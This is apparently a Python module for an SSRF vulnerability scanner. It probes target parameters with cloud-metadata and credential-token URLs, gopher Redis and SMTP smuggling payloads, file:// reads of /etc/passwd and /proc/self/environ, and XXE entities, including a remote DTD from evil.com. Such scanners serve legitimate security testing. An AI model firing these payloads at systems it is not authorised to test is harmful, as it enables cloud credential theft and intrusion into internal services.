"""
Advanced SSRF Scanner - Burp Suite Pro level.

Covers:
- DNS Rebinding attacks
- IMDSv2 (AWS Instance Metadata Service v2) bypass via target parameter
- Cloud provider metadata v2 endpoints via target parameter
- Gopher/HTTP/FTP/SMTP protocol smuggling
- FTP/SMTP SSRF
- Redis/SSH/MongoDB/Elasticsearch internal service exploitation
- Blind SSRF with OAST (callback correlation required)
- SSRF via PDF/XML/Office document processing
- SSRF via image processing libraries
- SSRF via URL validation bypasses

Key fixes:
- Baseline subtraction: probe response compared against baseline, only NEW content flagged
- Strong endpoint-specific signatures: no generic markers (id, label, http, server, images, login, 220)
- Target-parameter based: all checks send metadata URLs as parameter values, NOT direct host scans
- OAST requires callback correlation: no findings from sends alone
- No static page terms or payload reflection treated as SSRF
"""
from __future__ import annotations

import asyncio
import logging
import re
from dataclasses import dataclass
from typing import Optional
from urllib.parse import urljoin, urlparse

logger = logging.getLogger(__name__)


@dataclass
class AdvancedSSRFFinding:
    category: str
    severity: str
    url: str
    param: str
    evidence: str
    technique: str
    confidence: float = 0.7
    verified: bool = False
    payload: str = ""

    def to_dict(self) -> dict:
        return {
            "category": self.category,
            "severity": self.severity,
            "url": self.url,
            "param": self.param,
            "evidence": self.evidence[:1500],
            "technique": self.technique,
            "confidence": self.confidence,
            "verified": self.verified,
            "payload": self.payload[:2000],
        }


def _diff_new_content(baseline: str, probe: str) -> str:
    """Return content present in probe but NOT in baseline (simple substring diff)."""
    if not baseline:
        return probe
    if not probe:
        return ""
    baseline_set = set(baseline.split())
    probe_words = probe.split()
    new_words = [w for w in probe_words if w not in baseline_set]
    return " ".join(new_words[:200])


def _has_strong_signature(text: str, signatures: list[str]) -> tuple[bool, str]:
    """Check for strong, endpoint-specific signatures. Returns (matched, matched_signature)."""
    for sig in signatures:
        if sig in text:
            return True, sig
    return False, ""


class AdvancedSSRFScanner:
    """Advanced SSRF vulnerability scanner with baseline-aware detection."""

    def __init__(self, client, timeout: float = 15.0):
        self.client = client
        self.timeout = timeout
        self.findings: list[AdvancedSSRFFinding] = []

        # Cloud metadata endpoints - STRONG signatures only (no generic 'id', 'label', 'zone', etc.)
        # Each signature must be unique to that metadata service response structure
        self.metadata_endpoints = {
            "aws_imdsv2": {
                "url": "http://169.254.169.254/latest/api/token",
                "method": "PUT",
                "headers": {"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
                "followup": "http://169.254.169.254/latest/meta-data/",
                "headers_followup": {"X-aws-ec2-metadata-token": "{token}"},
                "signatures": [
                    "instance-id",
                    "ami-id",
                    "iam/security-credentials/",
                    "placement/availability-zone",
                    "local-ipv4",
                    "public-ipv4",
                ],
                "severity": "critical"
            },
            "aws_imdsv1": {
                "url": "http://169.254.169.254/latest/meta-data/",
                "signatures": [
                    "instance-id",
                    "ami-id",
                    "iam/security-credentials/",
                    "placement/availability-zone",
                ],
                "severity": "critical"
            },
            "aws_userdata": {
                "url": "http://169.254.169.254/latest/user-data",
                "signatures": [
                    "#!/bin/bash",
                    "#cloud-config",
                    "Content-Type:",
                    "MIME-Version:",
                ],
                "severity": "high"
            },
            "gcp_metadata": {
                "url": "http://metadata.google.internal/computeMetadata/v1/",
                "headers": {"Metadata-Flavor": "Google"},
                "signatures": [
                    "project/project-id",
                    "project/numeric-project-id",
                    "instance/id",
                    "instance/zone",
                    "instance/service-accounts/",
                ],
                "severity": "critical"
            },
            "gcp_service_account": {
                "url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
                "headers": {"Metadata-Flavor": "Google"},
                "signatures": [
                    '"access_token"',
                    '"expires_in"',
                    '"token_type"',
                ],
                "severity": "critical"
            },
            "azure_imds": {
                "url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
                "headers": {"Metadata": "true"},
                "signatures": [
                    '"vmId"',
                    '"subscriptionId"',
                    '"resourceGroupName"',
                    '"location"',
                    '"vmScaleSetName"',
                ],
                "severity": "critical"
            },
            "azure_managed_identity": {
                "url": "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
                "headers": {"Metadata": "true"},
                "signatures": [
                    '"access_token"',
                    '"token_type"',
                    '"expires_in"',
                    '"client_id"',
                ],
                "severity": "critical"
            },
            "digitalocean": {
                "url": "http://169.254.169.254/metadata/v1.json",
                "signatures": [
                    '"droplet_id"',
                    '"hostname"',
                    '"region"',
                    '"public_ipv4"',
                    '"vpcs"',
                ],
                "severity": "critical"
            },
            "alibaba": {
                "url": "http://100.100.100.200/latest/meta-data/",
                "signatures": [
                    "instance-id",
                    "region-id",
                    "zone-id",
                    "owner-account-id",
                    "serial-number",
                ],
                "severity": "critical"
            },
            "oracle": {
                "url": "http://169.254.169.254/opc/v2/instance/",
                "signatures": [
                    '"instanceId"',
                    '"compartmentId"',
                    '"availabilityDomain"',
                    '"shape"',
                ],
                "severity": "critical"
            },
            "packet": {
                "url": "http://metadata.packet.net/metadata",
                "signatures": [
                    '"id"',
                    '"hostname"',
                    '"plan"',
                    '"facility"',
                    '"operating_system"',
                ],
                "severity": "critical"
            },
            "vultr": {
                "url": "http://169.254.169.254/v1/metadata",
                "signatures": [
                    '"SUBID"',
                    '"hostname"',
                    '"region"',
                    '"v4_main_ip"',
                    '"v6_main_ip"',
                ],
                "severity": "critical"
            },
            "linode": {
                "url": "http://169.254.169.254/metadata",
                "signatures": [
                    '"instance_id"',
                    '"label"',
                    '"region"',
                    '"ipv4"',
                    '"ipv6"',
                ],
                "severity": "critical"
            },
            "scaleway": {
                "url": "http://169.254.42.42/conf",
                "signatures": [
                    '"ID"',
                    '"NAME"',
                    '"COMMERCIAL_TYPE"',
                    '"LOCATION"',
                    '"TAGS"',
                ],
                "severity": "critical"
            },
        }

        # Internal services - STRONG signatures only (no generic 'http', 'server', 'images', 'login', '220')
        self.internal_services = [
            ("redis", "127.0.0.1", 6379, "redis://", ["redis_version:", "redis_mode:", "role:"]),
            ("redis_ipv6", "::1", 6379, "redis://", ["redis_version:", "redis_mode:", "role:"]),
            ("mongodb", "127.0.0.1", 27017, "mongodb://", ["It looks like you are trying to access MongoDB over HTTP", "mongodb://"]),
            ("elasticsearch", "127.0.0.1", 9200, "http://", ['"cluster_name"', '"cluster_uuid"', '"version"']),
            ("elasticsearch_ipv6", "::1", 9200, "http://", ['"cluster_name"', '"cluster_uuid"', '"version"']),
            ("memcached", "127.0.0.1", 11211, "memcached://", ["STAT version", "STAT pid"]),
            ("mysql", "127.0.0.1", 3306, "mysql://", ["mysql_native_password", "caching_sha2_password"]),
            ("postgres", "127.0.0.1", 5432, "postgres://", ["PostgreSQL", "FATAL:"]),
            ("ssh", "127.0.0.1", 22, "ssh://", ["SSH-", "OpenSSH"]),
            ("ftp", "127.0.0.1", 21, "ftp://", ["220-", "220 "]),  # FTP banner must be followed by space or dash
            ("smtp", "127.0.0.1", 25, "smtp://", ["220 ", "250 ", "ESMTP"]),
            ("docker", "127.0.0.1", 2375, "http://", ['"Containers"', '"Images"', '"Driver"']),
            ("docker_tls", "127.0.0.1", 2376, "https://", ['"Containers"', '"Images"', '"Driver"']),
            ("kubernetes", "127.0.0.1", 6443, "https://", ['"kubernetes"', '"apiVersion"', '"kind"']),
            ("kubelet", "127.0.0.1", 10250, "https://", ["kubelet", "running"]),
            ("etcd", "127.0.0.1", 2379, "http://", ['"etcd"', '"cluster"', '"members"']),
            ("consul", "127.0.0.1", 8500, "http://", ['"consul"', '"services"', '"nodes"']),
            ("vault", "127.0.0.1", 8200, "http://", ['"sealed"', '"version"', '"cluster_name"']),
            ("prometheus", "127.0.0.1", 9090, "http://", ['"prometheus"', '"metrics"', '"go_version"']),
            ("grafana", "127.0.0.1", 3000, "http://", ['"grafana"', '"version"', '"buildstamp"']),
            ("jenkins", "127.0.0.1", 8080, "http://", ['"jenkins"', '"version"', '"jobs"']),
            ("jupyter", "127.0.0.1", 8888, "http://", ['"jupyter"', '"notebook"', '"version"']),
            ("rabbitmq", "127.0.0.1", 15672, "http://", ['"rabbitmq"', '"management"', '"cluster_name"']),
            ("cassandra", "127.0.0.1", 9042, "cassandra://", ["cassandra", "CQL"]),
            ("zookeeper", "127.0.0.1", 2181, "zookeeper://", ["zookeeper", "version"]),
            ("kafka", "127.0.0.1", 9092, "kafka://", ["kafka", "broker"]),
        ]

        # Protocol smuggling payloads
        self.protocol_payloads = {
            "gopher_redis": "gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aINFO%0d%0a",
            "gopher_redis_auth": "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0aAUTH%0d%0a$8%0d%0apassword%0d%0a",
            "gopher_redis_set": "gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aSET%0d%0a$4%0d%0atest%0d%0a$4%0d%0adata%0d%0a",
            "gopher_memcached": "gopher://127.0.0.1:11211/_set%20test%200%200%204%0d%0adata%0d%0a",
            "gopher_smtp": "gopher://127.0.0.1:25/_HELO%20localhost%0d%0aMAIL%20FROM%3A%3Ctest%40test.com%3E%0d%0aRCPT%20TO%3A%3Cvictim%40test.com%3E%0d%0aDATA%0d%0aSubject%3A%20Test%0d%0a%0d%0aTest%20email%0d%0a.%0d%0aQUIT%0d%0a",
            "dict_redis": "dict://127.0.0.1:6379/INFO",
            "dict_memcached": "dict://127.0.0.1:11211/stats",
            "file_local": "file:///etc/passwd",
            "file_win": "file:///C:/Windows/win.ini",
            "file_proc": "file:///proc/self/environ",
            "file_proc_cmdline": "file:///proc/self/cmdline",
            "file_proc_fd": "file:///proc/self/fd/0",
            "ftp_local": "ftp://127.0.0.1:21/",
            "ldap_local": "ldap://127.0.0.1:389/",
            "ldaps_local": "ldaps://127.0.0.1:636/",
        }

    async def _send_probe(self, url: str, param: str, payload: str, headers: dict = None) -> Optional[str]:
        """Send a probe payload via the target parameter and return response text."""
        try:
            h = {"Content-Type": "application/x-www-form-urlencoded"}
            if headers:
                h.update(headers)
            resp = await self.client.send(
                method="POST",
                url=url,
                data={param: payload},
                headers=h
            )
            if resp and resp.status == 200:
                return resp.text
        except Exception:
            pass
        return None

    async def _send_probe_raw(self, url: str, param: str, payload: str, method: str = "POST", headers: dict = None) -> Optional[str]:
        """Send a probe with custom method/headers."""
        try:
            h = headers or {"Content-Type": "application/x-www-form-urlencoded"}
            if method == "GET":
                # For GET, append as query param
                from urllib.parse import urlencode, urlparse, urlunparse
                parsed = urlparse(url)
                query = urlencode({param: payload})
                new_url = urlunparse(parsed._replace(query=query))
                resp = await self.client.send(method="GET", url=new_url, headers=h)
            else:
                resp = await self.client.send(method=method, url=url, data={param: payload}, headers=h)
            if resp and resp.status == 200:
                return resp.text
        except Exception:
            pass
        return None

    def _check_finding(self, baseline: str, probe_text: str, signatures: list[str],
                       category: str, severity: str, url: str, param: str,
                       technique: str, payload: str, confidence: float = 0.85) -> Optional[AdvancedSSRFFinding]:
        """Check if probe contains NEW strong signatures not in baseline."""
        if not probe_text:
            return None

        # Quick check: if ALL signatures are already in baseline, no finding possible
        if all(sig in baseline for sig in signatures):
            return None

        new_content = _diff_new_content(baseline, probe_text)
        if not new_content:
            return None

        matched, sig = _has_strong_signature(new_content, signatures)
        if not matched:
            # Also check full probe text in case diff missed context
            matched, sig = _has_strong_signature(probe_text, signatures)
            if matched:
                # Verify signature is NOT in baseline
                if sig in baseline:
                    return None

        if matched:
            return AdvancedSSRFFinding(
                category=category,
                severity=severity,
                url=url,
                param=param,
                evidence=f"{technique}: strong signature '{sig}' found in server response (absent from baseline)",
                technique=technique,
                confidence=confidence,
                verified=True,
                payload=payload
            )
        return None

    async def scan_dns_rebinding(self, url: str, param: str, baseline: str) -> list[AdvancedSSRFFinding]:
        """Scan for DNS rebinding vulnerabilities via target parameter."""
        findings = []
        rebinding_domains = [
            "rebind.it",
            "lock.cmpxchg8b.com",
            "dnsrebind.io",
        ]

        for domain in rebinding_domains:
            test_url = f"http://{domain}"
            probe_text = await self._send_probe(url, param, test_url)
            finding = self._check_finding(
                baseline, probe_text,
                ["127.0.0.1", "localhost", "169.254.169.254", "metadata.google.internal", "metadata.azure.com"],
                "ssrf", "high", url, param, "dns_rebinding", test_url, 0.7
            )
            if finding:
                findings.append(finding)
        return findings

    async def scan_imdsv2(self, url: str, param: str, baseline: str) -> list[AdvancedSSRFFinding]:
        """Scan for IMDSv2 bypass via target parameter (sends metadata URL as param value)."""
        findings = []
        imds = self.metadata_endpoints["aws_imdsv2"]

        # Send the token endpoint URL as parameter value
        token_url = imds["url"]
        probe_text = await self._send_probe_raw(url, param, token_url, method="PUT", headers=imds["headers"])
        if probe_text:
            # Check if token response leaked (should not happen in normal app)
            token_match = re.search(r'[A-Za-z0-9=_\-]{20,}', probe_text)
            if token_match:
                token = token_match.group(0)
                # Now try followup with token
                followup_headers = imds["headers_followup"].copy()
                followup_headers["X-aws-ec2-metadata-token"] = token
                followup_url = imds["followup"]
                meta_text = await self._send_probe_raw(url, param, followup_url, headers=followup_headers)
                finding = self._check_finding(baseline, meta_text, imds["signatures"],
                    "ssrf", imds["severity"], url, param, "imdsv2_bypass", followup_url, 0.9)
                if finding:
                    findings.append(finding)

        # Also try v1 fallback via parameter
        imds_v1 = self.metadata_endpoints["aws_imdsv1"]
        probe_text = await self._send_probe(url, param, imds_v1["url"])
        finding = self._check_finding(baseline, probe_text, imds_v1["signatures"],
            "ssrf", imds_v1["severity"], url, param, "imdsv1_fallback", imds_v1["url"], 0.9)
        if finding:
            findings.append(finding)

        return findings

    async def scan_cloud_metadata(self, url: str, param: str, baseline: str) -> list[AdvancedSSRFFinding]:
        """Scan for all cloud metadata endpoints via target parameter."""
        findings = []

        for name, endpoint in self.metadata_endpoints.items():
            if name in ["aws_imdsv2", "aws_imdsv1", "aws_userdata"]:
                continue

            probe_text = await self._send_probe(url, param, endpoint["url"], headers=endpoint.get("headers"))
            finding = self._check_finding(baseline, probe_text, endpoint["signatures"],
                "ssrf", endpoint["severity"], url, param, "cloud_metadata", endpoint["url"], 0.9)
            if finding:
                findings.append(finding)
                # Don't break - continue checking other endpoints

        return findings

    async def scan_internal_services(self, url: str, param: str, baseline: str) -> list[AdvancedSSRFFinding]:
        """Scan for internal service access via SSRF (target parameter)."""
        findings = []

        for name, host, port, scheme, signatures in self.internal_services:
            test_url = f"{scheme}{host}:{port}/"
            probe_text = await self._send_probe(url, param, test_url)
            finding = self._check_finding(baseline, probe_text, signatures,
                "ssrf", "high", url, param, "internal_service", test_url, 0.85)
            if finding:
                findings.append(finding)

        return findings

    async def scan_protocol_smuggling(self, url: str, param: str, baseline: str) -> list[AdvancedSSRFFinding]:
        """Scan for protocol smuggling (gopher, dict, file, ftp, ldap)."""
        findings = []

        for name, payload in self.protocol_payloads.items():
            probe_text = await self._send_probe(url, param, payload)
            if not probe_text:
                continue

            # Service-specific strong signatures
            sigs = []
            if "redis" in name:
                sigs = ["redis_version:", "redis_mode:", "role:"]
            elif "memcached" in name:
                sigs = ["STAT version", "STAT pid"]
            elif "file" in name:
                sigs = ["root:x:0:0:", "[fonts]", "PATH="]
            elif "smtp" in name:
                sigs = ["220 ", "250 ", "ESMTP"]
            elif "ftp" in name:
                sigs = ["220-", "220 "]

            finding = self._check_finding(baseline, probe_text, sigs,
                "ssrf", "critical" if "file" in name or "redis" in name else "high",
                url, param, "protocol_smuggling", payload, 0.9)
            if finding:
                findings.append(finding)

        return findings

    async def scan_url_validation_bypass(self, url: str, param: str, baseline: str) -> list[AdvancedSSRFFinding]:
        """Scan for URL validation bypasses with baseline-aware detection."""
        findings = []

        bypass_payloads = [
            "http://2130706433/",  # 127.0.0.1 as decimal
            "http://0x7F000001/",  # 127.0.0.1 as hex
            "http://0177.0.0.1/",  # 127.0.0.1 as octal
            "http://127.0.0.1:80/",  # Standard
            "http://127.0.0.1./",  # Trailing dot
            "http://127.0.0.1.1/",  # Extra octet
            "http://[::1]/",  # IPv6 localhost
            "http://[::ffff:7f00:1]/",  # IPv4-mapped IPv6
            "http://localhost/",  # Localhost
            "http://localhost.localdomain/",  # Localhost FQDN
            "http://127.1/",  # Short form
            "http://127.0.1/",  # Short form
            "http://127.0.0.1%23@evil.com/",  # Fragment confusion
            "http://127.0.0.1%2F@evil.com/",  # Path confusion
            "http://evil.com@127.0.0.1/",  # Userinfo confusion
            "http://127.0.0.1#@evil.com/",  # Fragment confusion
            "http://127.0.0.1?@evil.com/",  # Query confusion
            "http://127.0.0.1.nip.io/",
            "http://127.0.0.1.sslip.io/",
            "http://127.0.0.1.xip.io/",
        ]

        # Strong internal indicators (not generic terms)
        internal_signatures = [
            "instance-id", "ami-id", "iam/security-credentials/",
            "redis_version:", "redis_mode:", "role:",
            '"cluster_name"', '"cluster_uuid"',
            "root:x:0:0:", "[fonts]", "PATH=",
            "SSH-", "OpenSSH",
            "220-", "220 ", "250 ", "ESMTP",
            '"vmId"', '"subscriptionId"', '"resourceGroupName"',
            "project/project-id", "project/numeric-project-id",
        ]

        for payload in bypass_payloads:
            probe_text = await self._send_probe(url, param, payload)
            finding = self._check_finding(baseline, probe_text, internal_signatures,
                "ssrf", "high", url, param, "url_validation_bypass", payload, 0.8)
            if finding:
                findings.append(finding)

        return findings

    async def scan_blind_ssrf_oast(self, url: str, param: str, oast_domain: str) -> list[AdvancedSSRFFinding]:
        """Scan for blind SSRF using OAST - ONLY creates findings with callback correlation.

        NOTE: This scanner cannot verify OAST callbacks. Findings are NOT created here.
        Use external OAST correlation to confirm blind SSRF.
        """
        # No findings created without callback correlation
        # This method exists for API compatibility but returns empty
        return []

    async def scan_ssrf_via_documents(self, url: str, param: str, baseline: str) -> list[AdvancedSSRFFinding]:
        """Scan for SSRF via document processing (PDF, XML, Office) - baseline aware."""
        findings = []

        xxe_payloads = [
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', "application/xml"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>', "application/xml"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % remote SYSTEM "http://evil.com/evil.dtd">%remote;]><foo/>', "application/xml"),
        ]

        for payload, content_type in xxe_payloads:
            try:
                resp = await self.client.send(
                    method="POST",
                    url=url,
                    data=payload,
                    headers={"Content-Type": content_type}
                )
                if resp and resp.status == 200:
                    # Strong signatures only
                    sigs = ["root:x:0:0:", "instance-id", "ami-id", "iam/security-credentials/"]
                    finding = self._check_finding(baseline, resp.text, sigs,
                        "ssrf", "critical", url, param, "xxe_document", payload[:200], 0.9)
                    if finding:
                        findings.append(finding)
            except Exception:
                pass

        svg_payloads = [
            '<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="http://169.254.169.254/latest/meta-data/"/></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="http://127.0.0.1:6379/INFO"/></svg>',
        ]

        for payload in svg_payloads:
            try:
                resp = await self.client.send(
                    method="POST",
                    url=url,
                    data=payload,
                    headers={"Content-Type": "image/svg+xml"}
                )
                if resp and resp.status == 200:
                    sigs = ["instance-id", "ami-id", "redis_version:", "redis_mode:"]
                    finding = self._check_finding(baseline, resp.text, sigs,
                        "ssrf", "critical", url, param, "svg_ssrf", payload[:200], 0.9)
                    if finding:
                        findings.append(finding)
            except Exception:
                pass

        return findings

    async def scan_target(self, url: str, param: str = "url", oast_domain: str = None, baseline: str = "") -> list[AdvancedSSRFFinding]:
        """Scan a target for advanced SSRF vulnerabilities with baseline awareness."""
        all_findings = []

        logger.info(f"[advanced_ssrf] Scanning {url} param={param}")

        # Fetch baseline if not provided
        if not baseline:
            try:
                resp = await self.client.send(method="GET", url=url)
                if resp and resp.status == 200:
                    baseline = resp.text
            except Exception:
                baseline = ""

        all_findings.extend(await self.scan_dns_rebinding(url, param, baseline))
        all_findings.extend(await self.scan_imdsv2(url, param, baseline))
        all_findings.extend(await self.scan_cloud_metadata(url, param, baseline))
        all_findings.extend(await self.scan_internal_services(url, param, baseline))
        all_findings.extend(await self.scan_protocol_smuggling(url, param, baseline))
        all_findings.extend(await self.scan_url_validation_bypass(url, param, baseline))
        all_findings.extend(await self.scan_blind_ssrf_oast(url, param, oast_domain))
        all_findings.extend(await self.scan_ssrf_via_documents(url, param, baseline))

        self.findings.extend(all_findings)
        return all_findings


async def scan_advanced_ssrf(client, targets: list[tuple[str, str]], oast_domain: str = None) -> list[AdvancedSSRFFinding]:
    """Main entry point for advanced SSRF scanning.
    
    Args:
        client: HTTP client
        targets: List of (url, param_name) tuples
        oast_domain: Optional OAST domain for blind SSRF (callback correlation required externally)
    """
    scanner = AdvancedSSRFScanner(client)
    all_findings = []
    for url, param in targets:
        findings = await scanner.scan_target(url, param, oast_domain)
        all_findings.extend(findings)
    return all_findings